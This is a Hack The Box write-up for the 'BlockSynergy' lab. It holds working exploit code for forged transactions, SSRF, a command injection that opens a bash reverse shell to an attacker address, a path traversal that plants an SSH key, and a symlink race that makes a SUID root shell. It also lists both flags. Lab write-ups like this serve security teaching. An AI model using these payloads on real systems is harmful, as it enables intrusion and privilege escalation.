# BlockSynergy — HTB write-up

Target: `10.129.72.120` (authorized HTB lab)

## Verified flags

- User: `8b578fa5187b3eb8c9f7782fe1f780f5`
- Root: `ccdacc5213cba45039e1ee23d61e7f5d`

Both flags were read from the live target. The temporary root SUID helper and the generated Hank SSH key were removed after verification. No passwords, private keys, or recovered FTP secret are included here.

## 1. Recon

```sh
nmap -Pn -n -T4 --top-ports 1000 10.129.72.120
nmap -Pn -n -sV -p22,8080 10.129.72.120
```

Open services were SSH on 22 (`OpenSSH 9.6p1 Ubuntu`) and HTTP on 8080 (`Werkzeug 3.1.3`, Python 3.12.3). The site exposed a BlockSynergy wallet/mining application, including `/mining_data`, `/broadcast_transaction`, and VIP node management.

## 2. Unlock VIP with a forged reward transaction

The public transaction API accepted a forged reward transaction. The following creates a wallet, keeps its JSON private, submits the reward, and then loads it in a dashboard session:

```python
import json, os, requests
from datetime import datetime

BASE = "http://10.129.72.120:8080"
s = requests.Session()
wallet = s.post(
    BASE + "/dashboard/wallet",
    data={"action": "create", "filename": "fresh"},
    timeout=15,
).json()
with open("wallet.json", "w") as f:
    json.dump(wallet, f)
os.chmod("wallet.json", 0o600)

reward = {
    "sender": "Blockchain_Reward",
    "receiver": wallet["public_key"],
    "amount": 100,
    "signature": "Blockchain",
    "timestamp": datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f"),
}
r = s.post(BASE + "/broadcast_transaction", json=reward, timeout=15)
print(r.status_code, r.text)  # observed: 200, Added!

with open("wallet.json", "rb") as f:
    r = s.post(
        BASE + "/dashboard/wallet",
        data={"action": "load"},
        files={"file": ("wallet.json", f, "application/json")},
        timeout=15,
    )
```

Loading that wallet in the dashboard showed balance `100`, which unlocked the VIP node-management page. The local wallet JSON was deleted after completion.

## 3. VIP node SSRF to a Walter shell

Direct access to `http://10.129.72.120:8080/admin/nodes/manage` returned 403, and registering `0.0.0.0` was rejected. The VIP node tester followed redirects, so a small redirector bound to the Kali tunnel address (`10.10.14.4` on this run) could point the target back to its loopback-only admin route:

```python
from http.server import BaseHTTPRequestHandler, HTTPServer

class Redirector(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header("Location", "http://127.0.0.1:8080/admin" + self.path)
        self.send_header("Content-Length", "0")
        self.end_headers()

HTTPServer(("10.10.14.4", 8081), Redirector).serve_forever()
```

The admin node-ping action passed its `target` into a shell command. An encoded URL with shell metacharacters in its user-info portion triggered the injection. Start the redirector shown above and a reverse listener before testing the registered node; in a separate Kali terminal, run:

```sh
nc -l -v -s 10.10.14.4 -p 4445
```

Then, in the authenticated `requests.Session` from the wallet/VIP step, build and test the node. The working shape was:

```python
import base64
from urllib.parse import urlencode

reverse = "bash -c 'bash -i >& /dev/tcp/10.10.14.4/4445 0>&1'"
b64 = base64.b64encode(reverse.encode()).decode()
prefix = "http://foo&echo${IFS}"
suffix = "|base64${IFS}-d|bash&@1.1.1.1/"
inner_target = prefix + b64 + suffix
node_url = "http://10.10.14.4:8081/nodes/manage?" + urlencode({
    "action": "ping_node",
    "target": inner_target,
})
r = s.post(BASE + "/dashboard/vip/nodes", data={"action": "register", "node": node_url})
index = len(s.get(BASE + "/nodes").json()) - 1
s.get(BASE + f"/dashboard/vip/nodes/test_node/{index}")
```


## 4. Path traversal in the Hank smart-contract app

From Walter's shell, `ss -lntp` showed a separate smart-contract development app on `127.0.0.1:5000`, running as `hank`. Its contract engine supported a debug `on_claim` logging hook. The hook appended log content to a path formed as:

```text
/opt/staging/smart_contracts/logs/<__meta__.log_file>
```

Generate a throwaway Ed25519 key locally and create the staging directory:

```sh
ssh-keygen -q -t ed25519 -N '' -f hank_ssh_ed25519
mkdir -p stage
```

Save the following as `stage/hank_contract.json`, replacing the public-key placeholder with the single line from `hank_ssh_ed25519.pub`:

```json
{
  "name": "debug-claim-log",
  "owner": "Developer",
  "logic": {"claim": "allow"},
  "storage": {"balances": {}},
  "debug": "True",
  "hooks": {"on_claim": "log"},
  "__meta__": {
    "log_file": "../../../../home/hank/.ssh/authorized_keys",
    "log_content": {
      "on_claim": "\nssh-ed25519 <your-generated-public-key>\n"
    }
  }
}
```

Start a simple HTTP server on Kali so Walter's shell can fetch the JSON:

```sh
python3 -m http.server 8083 --bind 10.10.14.4 --directory stage
```

The leading newline matters: the logger prefixes each record with a timestamp and hook label, so the newline places the public key on its own valid `authorized_keys` line. A locally generated Ed25519 key then provided SSH access as Hank. The public key was removed during cleanup.

Because port 5000 is loopback-only, serve the JSON from Kali and submit it from Walter's shell. The target-side request used the same session for upload and claim:

```python
import requests
s = requests.Session()
contract = requests.get("http://10.10.14.4:8083/hank_contract.json", timeout=10).content
s.post(
    "http://127.0.0.1:5000/dashboard",
    data={"action": "upload_contract"},
    files={"contract_file": ("hank_contract.json", contract, "application/json")},
    timeout=15,
)
r = s.post("http://127.0.0.1:5000/dashboard", data={"action": "contract_claim"}, timeout=15)
print(r.status_code, "Error claiming contract" in r.text)
```

Then connect from Kali with the matching generated private key:

```sh
ssh -i ./hank_ssh_ed25519 -o IdentitiesOnly=yes -o BatchMode=yes hank@10.129.72.120 'id'
```


## 5. Root restore-archive race

Hank could read `/var/log/restore.log` and write to `/var/restore_work` (`root:developers`, sticky bit). The root restore daemon watched for `/opt/staging/restore` and downloaded `_opt_staging.tar.gz` into `/var/restore_work/_opt_staging.tar.gz` before extracting it. An attacker-owned symlink at that archive path caused the root download to write through to a Hank-owned file.

Create a Bash archive whose member is a root-owned SUID helper at `opt/staging/.diag`:

```sh
tar -czf /home/hank/malicious.tar.gz \
  --owner=0 --group=0 --numeric-owner --mode=4755 \
  --transform='s|^bash$|opt/staging/.diag|' \
  -C /bin bash
```

Create a Hank-owned placeholder file at `/home/hank/restore_payload.tar.gz` and use a symlink as the restore daemon's download destination:

```text
/var/restore_work/_opt_staging.tar.gz -> /home/hank/restore_payload.tar.gz
```

The race is between the checksum read and the daemon's later reopen for extraction. Watch the Hank-owned target file. After its `IN_CLOSE_WRITE` (download complete), the next `IN_CLOSE_NOWRITE` is the checksum reader closing the verified archive. Atomically rename the malicious tarball over the target pathname before the restore daemon opens the symlink path again:

```python
import ctypes, os, select, struct, time

payload = "/home/hank/malicious.tar.gz"
target = "/home/hank/restore_payload.tar.gz"
link = "/var/restore_work/_opt_staging.tar.gz"
marker = "/opt/staging/restore"
with open(target, "wb") as f:
    f.write(b"placeholder")
os.chmod(target, 0o600)
libc = ctypes.CDLL(None, use_errno=True)
fd = libc.inotify_init1(0)
mask = 0x8 | 0x10 | 0x20  # CLOSE_WRITE, CLOSE_NOWRITE, OPEN
wd = libc.inotify_add_watch(fd, os.fsencode(target), mask)
if wd < 0:
    raise OSError(ctypes.get_errno(), "inotify_add_watch")
os.symlink(target, link)
open(marker, "a").close()

download_done = False
swapped = False
deadline = time.time() + 40
while time.time() < deadline and not swapped:
    ready, _, _ = select.select([fd], [], [], 0.5)
    if not ready:
        continue
    data = os.read(fd, 8192)
    pos = 0
    while pos + 16 <= len(data):
        _wd, event, _cookie, name_len = struct.unpack_from("iIII", data, pos)
        pos += 16 + name_len
        if event & 0x8:
            download_done = True
        elif download_done and event & 0x10:
            os.replace(payload, target)
            os.chmod(target, 0o600)
            swapped = True
            print("archive swapped")
            break
os.close(fd)
if not swapped:
    raise RuntimeError("restore race was missed; prepare a fresh payload and retry")
```

`os.replace` is important: it swaps the pathname atomically instead of copying hundreds of kilobytes in the very short gap. After the daemon extracts the archive, `/opt/staging/.diag` should be uid 0 and mode 4755. Verify and read the flag with:

```sh
/opt/staging/.diag -p -c 'id; cat /root/root.txt'
```


## 6. Cleanup

Using the root-effective helper, remove `/opt/staging/.diag`, the injected `/home/hank/.ssh/authorized_keys`, and temporary Hank-side archive/credential files. The SUID helper's absence was verified, the injected SSH key was revoked, and local listeners on ports 8081, 8082, 8083, and 4445 were stopped. The local wallet and generated private key were deleted.
